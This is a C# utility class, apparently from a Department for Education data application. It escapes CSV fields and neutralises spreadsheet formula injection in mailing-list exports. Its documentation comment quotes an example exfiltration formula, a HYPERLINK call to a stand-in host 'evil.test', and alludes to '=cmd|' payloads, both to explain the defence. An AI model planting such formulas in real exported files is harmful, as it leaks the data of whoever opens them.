using System.Text;

namespace DfE.CheckPerformanceData.Application.Common;

/// <summary>
/// Turns a value into one CSV field that is safe both to parse and to open.
///
/// Two separate problems, and the second is the one usually missed.
///
/// <para><b>Parsing (RFC 4180).</b> A field containing a comma, a quote or a line break must be
/// wrapped in quotes with embedded quotes doubled, or the file silently reads back with the wrong
/// number of columns.</para>
///
/// <para><b>Formula injection.</b> Excel, LibreOffice and Google Sheets treat a cell beginning
/// <c>=</c>, <c>+</c>, <c>-</c>, <c>@</c>, tab or carriage return as a formula, not text. A value
/// of <c>=HYPERLINK("http://evil.test?x="&amp;A1,"Click")</c> exfiltrates the row when somebody
/// opens the download, and <c>=cmd|…</c> has historically been worse. Quoting does not help: the
/// spreadsheet strips the quotes and evaluates what is inside. The fix is to prefix a single
/// apostrophe, which those applications read as "treat the rest as literal text" and do not
/// display.</para>
///
/// <para>This matters here because a mailing-list export is a file of addresses and organisation
/// names that a human downloads and double-clicks, and organisation names are not ours.</para>
/// </summary>
public static class CsvField
{
    // The characters a spreadsheet will treat as beginning a formula. Tab and carriage return are
    // included because a leading one is stripped before the rest is evaluated.
    private const string FormulaTriggers = "=+-@\t\r";

    /// <summary>Escapes one field. Null becomes an empty field.</summary>
    public static string Escape(string? value)
    {
        if (string.IsNullOrEmpty(value)) return string.Empty;

        var text = value;

        // Neutralise first, quote second. Doing it the other way round would put the apostrophe
        // inside the quotes where the spreadsheet strips it along with them.
        if (FormulaTriggers.Contains(text[0]))
            text = "'" + text;

        if (text.IndexOfAny([',', '"', '\n', '\r']) < 0)
            return text;

        return "\"" + text.Replace("\"", "\"\"") + "\"";
    }

    /// <summary>
    /// Escapes one field and always wraps it in quotes, for writers whose existing output is
    /// unconditionally quoted. Quoting a field that does not need it is still valid RFC 4180 and
    /// parses identically — this exists so adding the formula guard to an established export does
    /// not also change the bytes it produces.
    /// </summary>
    public static string EscapeQuoted(string? value)
    {
        if (value is null) return "\"\"";

        var text = value;

        // Neutralise before quoting, for the same reason as above: inside the quotes the
        // spreadsheet strips the apostrophe along with them and evaluates what is left.
        if (text.Length > 0 && FormulaTriggers.Contains(text[0]))
            text = "'" + text;

        return "\"" + text.Replace("\"", "\"\"") + "\"";
    }

    /// <summary>Joins escaped fields into one CSV row, without a line terminator.</summary>
    public static string Row(params string?[] fields) =>
        string.Join(",", fields.Select(Escape));

    /// <summary>Appends an escaped row and a CRLF terminator, as RFC 4180 specifies.</summary>
    public static void AppendRow(StringBuilder builder, params string?[] fields) =>
        builder.Append(Row(fields)).Append("\r\n");
}
